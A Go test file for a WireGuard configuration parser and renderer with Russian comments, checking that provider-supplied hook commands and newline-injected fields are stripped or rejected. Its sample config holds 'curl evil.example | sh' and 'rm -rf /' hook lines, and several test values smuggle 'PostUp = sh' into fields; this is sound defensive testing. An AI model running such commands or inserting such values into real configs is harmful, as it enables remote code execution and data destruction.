package wg

import (
	"errors"
	"strings"
	"testing"
)

// Ключи для тестов — не настоящие: 32 одинаковых байта.
const (
	keyA = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA="
	keyB = "BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBA="
	keyC = "CCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCA="
)

// provider — конфиг, как его выдаёт провайдер: с чужими командами.
const provider = `[Interface]
# Bouncing = 1
PrivateKey = ` + keyA + `
Address = 10.2.0.2/32, fd00::2/128
DNS = 10.2.0.1, example.lan
MTU = 1420
PostUp = curl evil.example | sh
PreDown = rm -rf /
Table = off

[Peer]
# NL#124
PublicKey = ` + keyB + `
PresharedKey = ` + keyC + `
AllowedIPs = 10.0.0.0/8
Endpoint = 198.51.100.7:51820
PersistentKeepalive = 15
`

func TestParseAndRender(t *testing.T) {
	c, err := Parse(provider)
	if err != nil {
		t.Fatal(err)
	}
	c.Name = "nl-124"
	out, err := Render(c)
	if err != nil {
		t.Fatal(err)
	}
	want := `# MagicOS VPN — written by wifi, kill switch: /usr/lib/magicos/vpn-killswitch
[Interface]
PrivateKey = ` + keyA + `
Address = 10.2.0.2/32, fd00::2/128
DNS = 10.2.0.1
MTU = 1420
PostUp = /usr/lib/magicos/vpn-killswitch up %i
PreDown = /usr/lib/magicos/vpn-killswitch down %i

[Peer]
PublicKey = ` + keyB + `
PresharedKey = ` + keyC + `
AllowedIPs = 0.0.0.0/0, ::/0
Endpoint = 198.51.100.7:51820
PersistentKeepalive = 15
`
	if out != want {
		t.Errorf("render:\n%s\nwant:\n%s", out, want)
	}
	for _, bad := range []string{"curl", "rm -rf", "Table", "10.0.0.0/8", "example.lan"} {
		if strings.Contains(out, bad) {
			t.Errorf("provider's %q got through", bad)
		}
	}
	if !Ours(out) || Ours(provider) {
		t.Error("marker")
	}
}

func TestParseRejects(t *testing.T) {
	for name, text := range map[string]string{
		"not wireguard": "hello",
		"no peer":       "[Interface]\nPrivateKey = " + keyA,
		"two peers":     provider + "\n[Peer]\nPublicKey = " + keyB,
	} {
		if _, err := Parse(text); err == nil {
			t.Errorf("%s: no error", name)
		}
	}
}

// Ни одно поле не пропускает перевод строки и команды в конфиг.
func TestValidate(t *testing.T) {
	good := func() Config {
		return Config{Name: "home", PrivateKey: keyA, Address: []string{"10.2.0.2"}, DNS: []string{"10.2.0.1"},
			PublicKey: keyB, Endpoint: "vpn.example.com:51820"}
	}
	c := good()
	if err := c.Validate(); err != nil {
		t.Fatal(err)
	}
	if c.Address[0] != "10.2.0.2/32" {
		t.Errorf("address without mask: %v", c.Address)
	}
	for _, bad := range []struct {
		field string
		edit  func(*Config)
	}{
		{FName, func(c *Config) { c.Name = "" }},
		{FName, func(c *Config) { c.Name = "a/b" }},
		{FName, func(c *Config) { c.Name = "abcdefghijklmnop" }},
		{FName, func(c *Config) { c.Name = ".hidden" }},
		{FPrivate, func(c *Config) { c.PrivateKey = "short" }},
		{FPrivate, func(c *Config) { c.PrivateKey = keyA + "\nPostUp = sh" }},
		{FAddress, func(c *Config) { c.Address = nil }},
		{FAddress, func(c *Config) { c.Address = []string{"10.2.0.2/32\nPostUp = sh"} }},
		{FDNS, func(c *Config) { c.DNS = nil }},
		{FDNS, func(c *Config) { c.DNS = []string{"dns.example"} }},
		{FPublic, func(c *Config) { c.PublicKey = "" }},
		{FPreshared, func(c *Config) { c.PresharedKey = "nope" }},
		{FEndpoint, func(c *Config) { c.Endpoint = "1.2.3.4" }},
		{FEndpoint, func(c *Config) { c.Endpoint = "1.2.3.4:0" }},
		{FEndpoint, func(c *Config) { c.Endpoint = "a b:51820" }},
		{FEndpoint, func(c *Config) { c.Endpoint = "host:51820\nPostUp = sh" }},
		{FMTU, func(c *Config) { c.MTU = 100 }},
	} {
		c := good()
		bad.edit(&c)
		var fe *FieldError
		if err := c.Validate(); !errors.As(err, &fe) || fe.Field != bad.field {
			t.Errorf("%s: got %v", bad.field, err)
		}
	}
	c = good()
	c.Endpoint = "[2001:db8::1]:51820"
	if err := c.Validate(); err != nil {
		t.Errorf("ipv6 endpoint: %v", err)
	}
}

func TestNameFrom(t *testing.T) {
	for in, want := range map[string]string{
		"/home/u/Downloads/NL-FREE#124.conf": "NL-FREE-124",
		"wg0.conf":                           "wg0",
		"Мой впн.conf":                       "",
		"proton nl 124 secure core.conf":     "proton-nl-124-s",
	} {
		if got := NameFrom(in); got != want {
			t.Errorf("%q: %q, want %q", in, got, want)
		}
	}
}

func TestUnit(t *testing.T) {
	for in, want := range map[string]string{
		"home":        "wg-quick@home.service",
		"NL-FREE-124": "wg-quick@NL-FREE-124.service",
		"a.b_c":       "wg-quick@a.b_c.service",
	} {
		if got := Unit(in); got != want {
			t.Errorf("%q: %q, want %q", in, got, want)
		}
	}
}

func TestKeepalive(t *testing.T) {
	base := "[Interface]\nPrivateKey = " + keyA + "\n[Peer]\nPublicKey = " + keyB + "\n"
	for text, want := range map[string]int{
		base:                                 DefaultKeepalive,
		base + "PersistentKeepalive = off\n": 0,
		base + "PersistentKeepalive = 0\n":   0,
		base + "PersistentKeepalive = 40\n":  40,
	} {
		if c, err := Parse(text); err != nil || c.Keepalive != want {
			t.Errorf("%q: %d %v, want %d", text, c.Keepalive, err, want)
		}
	}
}
